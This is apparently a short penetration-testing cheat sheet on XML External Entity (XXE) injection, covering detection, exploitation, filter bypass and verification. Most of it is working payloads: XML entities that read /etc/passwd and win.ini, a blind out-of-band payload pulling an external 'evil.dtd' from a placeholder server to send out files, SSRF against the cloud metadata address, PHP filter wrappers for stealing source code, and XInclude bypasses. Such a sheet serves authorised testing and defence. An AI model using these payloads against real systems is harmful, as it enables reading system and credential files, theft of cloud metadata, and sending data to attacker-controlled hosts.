# XML External Entity (XXE) Injection

## Detect
- Any endpoint that accepts XML: `Content-Type: application/xml`, SOAP, SVG upload, DOCX/XLSX (OOXML is zip+XML), RSS, SAML, `.docx` import, or a form that round-trips XML. Try switching a JSON body to XML.
- Inject a DOCTYPE with an external entity that reads a local file and reflects it back.

## Exploit
- In-band file read:
  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
  <r>&x;</r>
  ```
  Response containing `root:x:0:0:` = confirmed. Windows: `file:///c:/windows/win.ini`.
- Blind / out-of-band (no reflection): external DTD + OAST:
  ```xml
  <!DOCTYPE r [<!ENTITY % p SYSTEM "http://OAST/evil.dtd"> %p;]>
  ```
  where evil.dtd exfiltrates a file via a parameter entity to your server. A callback = blind XXE.
- SSRF via XXE: `<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">`.
- Error-based exfil: force the parser to include file contents in an error message.
- PHP wrappers: `php://filter/convert.base64-encode/resource=index.php` to read source.

## Bypass
- If `<!DOCTYPE>` is blocked, try XInclude (`<xi:include href="file:///etc/passwd"/>` with the XInclude namespace) inside a value the app inserts into XML.
- Parameter entities work when general entities are blocked.

## Verify
- `/etc/passwd` or `win.ini` content in the response (in-band), or an OAST callback (blind). Never claim RCE from XXE alone.
